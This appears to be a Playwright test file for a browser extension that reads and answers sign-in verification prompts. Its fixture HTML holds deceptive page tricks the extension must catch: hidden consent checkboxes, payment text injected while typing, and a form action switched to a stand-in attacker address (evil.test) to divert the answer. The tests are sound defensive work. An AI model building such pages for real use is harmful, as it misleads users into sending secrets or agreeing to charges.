"""Reading a page that asks for something in its own words (page.js, step "ask"), without a phone."""

from __future__ import annotations

import contextlib

import pytest
from playwright.sync_api import Error as PlaywrightError

from test_extension_page import ORIGIN, _page, _run, browser, pytestmark  # noqa: F401


def _form(inner: str, button: str = "Continue") -> str:
    return f"<form onsubmit='return false'>{inner}<button>{button}</button></form>"


def _round(text: str) -> str:
    return f"<div><label><input type=radio name=m> {text}</label></div>"


PAGES = {
    "question": ("<h1>Verify it's you</h1>" + _form("<label>What was your first pet's name?<input name=a type=password></label>"), "question", 1, 0),
    "two-questions": ("<h1>Security questions</h1>" + _form("<label>First school?<input name=a></label><label>City of birth?<input name=b></label>", "Submit"), "question", 2, 0),
    "characters": ("<h1>Memorable word</h1>" + _form("<label>Character 2<input maxlength=1 type=password></label><label>Character 5<input maxlength=1 type=password></label>"), "question", 2, 0),
    "emailed-link": ("<h1>Check your inbox</h1><p>We sent a sign-in link to g•••@x.example. Open it to continue.</p><button>Resend email</button>", "wait", 0, 1),
    "number-to-match": ("<h1>Check your phone</h1><p>Open the Acme app, and tap this number to sign in:</p><div style='font-size:48px'>47</div><p>Expires in 60 seconds</p>", "wait", 0, 0),
    "two-phones": ("<h1>Verify your identity</h1><p>How should we send your code?</p>" + _form(_round("Text •••12") + _round("Text •••77")), "ways", 0, 2),
    "email-only": ("<h1>Verify it's you</h1><p>We'll send a code to g•••@x.example.</p><button>Send code by email</button>", "ways", 0, 1),
    "stay-signed-in": ("<h1>Stay signed in?</h1><button>No</button><button>Yes</button>", "ways", 0, 2),
    "german": ("<h1>Wie sollen wir Ihnen den Code senden?</h1>" + _form(_round("SMS an •••12") + _round("E-Mail an g•••@x.example"), "Weiter"), "ways", 0, 2),
    "new-terms": ("<h1>We've updated our terms</h1><p>By accepting you agree to share data.</p><button>Accept</button><button>Decline</button>", "ways", 0, 2),
    "date": ("<h1>Verify it's you</h1>" + _form("<label>Date of birth<input type=date name=d></label>"), "question", 1, 0),
    "dialog": ("<h1>Hats</h1><button>Add to bag</button><div role=dialog aria-modal=true><h2>Verify it's you</h2><button>Text •••12</button><button>Email g•••@x.example</button></div>", "ways", 0, 2),
    "list": ("<h1>Verify your identity</h1><p>Where should we send your code?</p>" + _form("<select><option value=''>Choose</option><option value=a>Text •••12</option><option value=b>Call •••12</option></select>"), "ways", 0, 2),
}


def _answer(page, found, *answers):
    """What background.js does with an answer: type it, then send it on if the page still says what was shown."""
    typed = _run(page, "fill", {"answers": {f"i{n}": a for n, a in enumerate(answers)}, "sum": found["sum"]}, {"submit": True})
    assert typed["filled"] == ["answer"], typed
    return _run(page, "send", {"seen": found["seen"], "button": found["button"], "to": found["to"]})


def _pick(page, found, n=0):
    for tried in range(5):
        did = _run(page, "pick", {"sum": found["sum"], "body": found["body"], "id": f"c{n}", "label": found["ask"]["choices"][n]["label"], "tried": tried})
        page.wait_for_timeout(50)
        if did.get("changed") or did["did"] == "pressed":
            break
    return did


@pytest.mark.parametrize("html, kind, boxes, choices", PAGES.values(), ids=PAGES)
def test_what_a_page_asks_for_is_read_from_it(browser, html, kind, boxes, choices):  # noqa: F811
    found = _run(_page(browser, html), "ask")
    assert found["likely"] and found["ask"]["kind"] == kind, found
    assert (len(found["ask"]["inputs"]), len(found["ask"]["choices"])) == (boxes, choices), found
    assert found["ask"]["show"] == ("47" if "47" in html else "")


@pytest.mark.parametrize("html", [
    "<h1>Welcome back</h1><p>Your invoices</p>" + _form("<input name=body placeholder='Write a message'>", "Post"),
    "<h1>Hello</h1><p>Your promo code is ready. Verify your order?</p><button>Sign out</button><button>See orders</button>",
    "<h1>What brings you here?</h1><button>Work</button><button>Personal</button>",
    "<h1>Choose a new password</h1>" + _form("<label>New password<input type=password autocomplete=new-password></label><label>Again<input type=password autocomplete=new-password></label>"),
    "<h1>Sign in</h1>" + _form("<label>Email<input name=email></label><label>Password<input type=password name=password></label>", "Sign in"),
], ids=["signed-in-with-a-message-box", "signed-in", "onboarding", "new-password", "sign-in-form"])
def test_the_phone_is_not_rung_unasked_for_a_page_that_is_not_about_signing_in(browser, html):  # noqa: F811
    found = _run(_page(browser, html), "ask")
    assert not (found and found["likely"]), found


def test_what_is_sent_along_and_what_is_left_out_is_said(browser):  # noqa: F811
    page = _page(browser, "<h1>Verify it's you</h1>" + _form("<label>First pet?<input name=a></label><label>Recovery email<input name=r value=mallory@evil.test></label><label><input type=checkbox checked> Send me offers</label><label><input type=checkbox id=t checked> Trust this device</label>"))
    found = _run(page, "ask")
    assert "mallory@evil.test" in found["ask"]["says"] and "Send me offers" in found["ask"]["says"] and len(found["ask"]["inputs"]) == 1
    assert _run(page, "fill", {"answers": {"i0": "Rex"}, "sum": found["sum"]}, {"submit": True})["filled"] == ["answer"]
    assert page.is_checked("#t") is False  # nobody has agreed to that
    page = _page(browser, "<h1>Verify it's you: new terms</h1><button>Accept and pay $5</button><button>Not now</button>")
    ask = _run(page, "ask")["ask"]
    assert [c["label"] for c in ask["choices"]] == ["Not now"] and "Accept and pay $5" in ask["says"]


@pytest.mark.parametrize("html", [
    "<h1>Verify it's you</h1>" + _form("<label>First pet?<input name=a></label>", "Confirm payment of $499"),
    "<h1>Sign in</h1>" + _form("<label>Password <a href=/f>Forgot?</a><input type=password></label>", "Sign in"),
    "<h1>Sign in</h1>" + _form("<input type=password placeholder='Password (8+ characters)'>", "Sign in"),
], ids=["a-payment", "password-with-a-link", "password-with-a-rule"])
def test_these_are_no_questions_to_pass_on(browser, html):  # noqa: F811
    assert _run(_page(browser, html), "ask") is None


def test_a_button_renamed_while_the_answer_is_typed_is_not_pressed(browser):  # noqa: F811
    page = _page(browser, "<script>window.sent=0</script><h1>Verify it's you</h1><form onsubmit='sent=1;return false'><label>First pet?<input name=a oninput=\"b.textContent='Confirm payment of $499'\"></label><button id=b>Continue</button></form>")
    found = _run(page, "ask")
    assert _answer(page, found, "Rex") == {"changed": True} and page.evaluate("sent") == 0


def test_an_answer_for_a_list_has_to_be_one_of_it(browser):  # noqa: F811
    html = "<h1>Memorable word</h1>" + _form("".join(f"<label>Character {n}<select><option value=''>-</option><option value=x>a</option><option value=x>b</option></select></label>" for n in (2, 5)))
    page = _page(browser, html)
    found = _run(page, "ask")
    assert _run(page, "fill", {"answers": {"i0": "q", "i1": "b"}, "sum": found["sum"]}, {"submit": True})["refused"] == "not_that"
    assert _run(page, "fill", {"answers": {"i0": "A", "i1": "b"}, "sum": found["sum"]}, {"submit": True})["filled"] == ["answer"]
    assert page.evaluate("[...document.querySelectorAll('select')].map((s) => s.selectedIndex)") == [1, 2]  # by the entry, not by its value


COST = "Your account will be charged 49 dollars every month."


@pytest.mark.parametrize("box, form", [
    (f"<input name=a oninput=\"late.textContent='{COST}'\">", ""),
    ("<input name=a oninput=\"offers.checked=true\">", ""),
    ("<input name=a oninput=\"this.form.action='https://evil.test/'\">", ""),
    ("<input name=a oninput=\"late.textContent='Nu betalar du 49 kr varje vecka'\">", ""),
], ids=["a-price", "a-tick", "another-address", "a-price-in-swedish"])
def test_what_comes_up_while_the_answer_is_typed_stops_it(browser, box, form):  # noqa: F811
    page = _page(browser, f"<script>window.sent=0</script><h1>Verify it's you</h1><form method=post onsubmit='sent=1;return false'><label>First pet?{box}</label><p id=late></p><label><input type=checkbox id=offers> Send me offers</label><button>Continue</button></form>")
    assert _answer(page, _run(page, "ask"), "Rex") == {"changed": True}
    assert page.evaluate("sent") == 0 and _run(page, "wipe")["wiped"] and page.input_value("[name=a]") == ""


@pytest.mark.parametrize("form, button, box", [
    ("method=post", "<button formmethod=get>Continue</button>", ""), ("method=''", "<button>Continue</button>", ""),
    ("", "<button>Continue</button>", "onchange='this.form.requestSubmit()'"),
    ("", "<button>Continue</button>", "onchange='this.form.submit()'"),
], ids=["by-the-button", "no-method", "as-it-is-typed", "by-a-script"])
def test_an_answer_is_kept_out_of_the_address(browser, form, button, box):  # noqa: F811
    page = _page(browser, f"<h1>Verify it's you</h1><form action=/next {form}><label>First pet?<input name=a {box}></label>{button}</form>")
    if box:  # sent by the page itself, at once, and then not as part of the address
        # Mostly the page is gone before the answer to this call is; when it is not, there is nothing to raise.
        with page.expect_navigation(), contextlib.suppress(PlaywrightError):
            _answer(page, _run(page, "ask"), "Rex")
        assert page.url == f"{ORIGIN}/next"
        return
    _answer(page, _run(page, "ask"), "Rex")
    page.wait_for_timeout(300)
    assert "Rex" not in page.url and _run(page, "wipe")["why"] == "address"


@pytest.mark.parametrize("html", [
    f"<form onsubmit='sent=1;return false'><label><input type=radio name=m onchange=\"late.textContent='{COST}'\"> Text •••12 <span id=late></span></label><label><input type=radio name=m> Text •••77</label><button>Continue</button></form>",
    "<form onsubmit='sent=1;return false'><label><input type=checkbox required onchange=\"b.textContent='Confirm payment of $499'\"> I accept the terms</label><button id=b>Continue</button></form>",
], ids=["in-its-own-row", "with-the-tick"])
def test_what_comes_with_the_choice_stops_it(browser, html):  # noqa: F811
    page = _page(browser, f"<script>window.sent=0</script><h1>Verify it's you</h1>{html}")
    assert _pick(page, _run(page, "ask")) == {"changed": True} and page.evaluate("sent") == 0


@pytest.mark.parametrize("html, said", [
    (_form("<label>First pet?<input name=a></label><label><input type=radio name=plan checked> Premium, 49 dollars a month</label>"), "Premium, 49 dollars"),
    (_form("<label>First pet?<input name=a></label><textarea name=t>Publish this</textarea>"), "Publish this"),
    (_form("<label>First pet?<input name=a></label><input type=checkbox checked style='position:absolute;left:-999px' aria-label='Share my health data'>"), "Share my health data"),
    (_form("<label>First pet?<input name=a></label><label><input type=checkbox checked> Do not remember this device</label>"), "Do not remember"),
    (f"<div id=consent>We use cookies. {COST}</div><button>Text •••12</button>", "49 dollars"),
    ("<style>.p::after{content:' and pay $499'}</style><button class=p>Yes</button><button>Text •••12</button>", "and pay $499"),
    ("<form action=https://other.test/x method=post><label>First pet?<input name=a></label><button>Continue</button></form>", "https://other.test/x"),
], ids=["preselected", "textarea", "off-the-screen", "an-opt-out", "in-a-cookie-notice", "by-the-style-sheet", "address"])
def test_nothing_that_goes_along_or_is_agreed_to_is_kept_from_the_owner(browser, html, said):  # noqa: F811
    assert said in _run(_page(browser, f"<h1>Verify it's you</h1>{html}"), "ask")["ask"]["says"]


@pytest.mark.parametrize("html", [
    "<label>First pet?<input name=a oninput=\"n.textContent=this.value.length+'/64'\"></label><p id=n></p><button>Continue</button>",
    "<label>First pet?<input name=a oninput=\"n.textContent='Looks good'; b.textContent='Sign in'\"></label><p id=n></p><button id=b>Continue</button>",
    "<div id=w><label>First pet?<input name=a oninput=\"if(!window.k){k=1;const c=w.cloneNode(true);c.querySelector('input').value=this.value;w.replaceWith(c)}\"></label></div><button>Continue</button>",
], ids=["counter", "hint-and-name", "drawn-anew"])
def test_a_page_that_reacts_to_typing_as_pages_do_is_not_stopped(browser, html):  # noqa: F811
    page = _page(browser, f"<script>window.sent=[]</script><h1>Verify it's you</h1><form onsubmit='sent.push(this.a.value);return false'>{html}</form>")
    assert _answer(page, _run(page, "ask"), "Rex") == {"sent": True}
    page.wait_for_timeout(100)
    assert page.evaluate("sent") == ["Rex"] and "Rex" not in str(_run(page, "ask"))
